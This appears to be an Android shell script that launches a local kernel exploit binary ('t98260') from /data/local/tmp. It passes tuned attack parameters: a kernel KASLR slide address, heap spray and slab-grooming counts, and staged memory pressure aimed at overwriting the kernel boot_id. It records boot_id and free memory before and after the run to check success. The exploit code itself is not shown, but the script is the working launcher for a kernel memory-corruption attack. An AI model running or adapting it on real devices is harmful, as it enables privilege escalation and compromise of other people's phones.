#!/system/bin/sh
cd /data/local/tmp
echo "boot_id before: $(cat /proc/sys/kernel/random/boot_id)"
echo "memfree before: $(grep MemFree /proc/meminfo)"
rm -f pp.log
timeout 260 ./t98260 --slide 0x2738880000 --target bootid \
    --prefill 14000 --pushers 90 \
    --msf-pre 2000 --msf-slabs 100 --msf-stages 6 --msf-stage-ms 25 \
    --groom 3 --pre-pressure 0 --spray 4000 --rounds 1 > pp.log 2>&1
echo "rc=$?"
echo "bytes=$(wc -c < pp.log)"
grep -E "pre-pressure|zombie|window|stage [0-9]|final|reaped|ORACLE|oracle|boot_id" pp.log | tail -16
echo "memfree after: $(grep MemFree /proc/meminfo)"
echo "boot_id after : $(cat /proc/sys/kernel/random/boot_id)"
